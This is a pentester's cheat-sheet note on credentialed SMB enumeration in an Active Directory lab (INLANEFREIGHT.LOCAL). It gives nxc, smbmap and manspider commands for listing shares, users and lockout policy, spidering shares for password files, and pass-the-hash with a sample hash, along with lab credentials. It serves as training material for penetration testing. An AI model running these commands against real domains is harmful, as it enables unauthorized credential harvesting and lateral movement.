# 05 — SMB (Domain Context)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You hold a domain cred (or null/guest) and want shares, users, and policy from a DC/member over 445.
>
> **FLOW:** NULL/GUEST → AUTHED ENUM → SPIDER SHARES → LOOT → REUSE
>
> **PRIMARY CHECKS:** `nxc smb` · `smbclient` · `smbmap` · `enum4linux-ng`
>
> **GOAL:** Turn SMB access into users, password policy, and files containing creds.

> [!INFO]
> Generic/unauth SMB is in [[📂 07_SMB]]. This note is the **domain-credentialed** workflow.

## WHEN
Port **445** on a domain host and you hold at least `forend:Klmcargo2` (or null/guest is allowed on `172.16.5.5`).

## CHECK
- Null session / guest enabled? Signing required (relay potential)?
- Which shares are readable/writable with your cred?
- Shares named `SYSVOL`, `NETLOGON`, `Department Shares`, `IT`, `Backups`?

## COMMAND
```bash
# Host / signing / domain overview
nxc smb 172.16.5.5 -u forend -p Klmcargo2

# Shares + effective permissions
nxc smb 172.16.5.5 -u forend -p Klmcargo2 --shares
smbmap -H 172.16.5.5 -u forend -p Klmcargo2

# Pull users, groups, and the password/lockout policy (feeds spraying)
nxc smb 172.16.5.5 -u forend -p Klmcargo2 --users
nxc smb 172.16.5.5 -u forend -p Klmcargo2 --groups
nxc smb 172.16.5.5 -u forend -p Klmcargo2 --pass-pol

# Spider every readable share for secrets
nxc smb 172.16.5.5 -u forend -p Klmcargo2 -M spider_plus
manspider 172.16.5.0/23 -u forend -p Klmcargo2 -f password passwd .kdbx .config
```

## OUTPUT
A share/permission map, a user list, and the lockout policy (threshold + window) — the three things you need before spraying or looting. Snaffler/spider_plus flags config files, scripts, and `.kdbx` vaults automatically.

## NEXT
- Writable share the target executes → SCF/LNK capture → [[🕸️ 16_LLMNR_NBTNS]]
- Found creds in a file → validate everywhere → [[🍘 CrackMapExec-Flow]]
- Have policy → spray safely → [[💦 09_Password_Spraying]]

## ALTERNATIVE
```bash
# Pass-the-Hash instead of a password
nxc smb 172.16.5.25 -u forend -H 2B576ACBE6BCFDA7294D6BD18041B8FE
# Kerberos auth when NTLM is disabled (needs a ticket in KRB5CCNAME)
nxc smb ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL -u forend -p Klmcargo2 -k
```

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

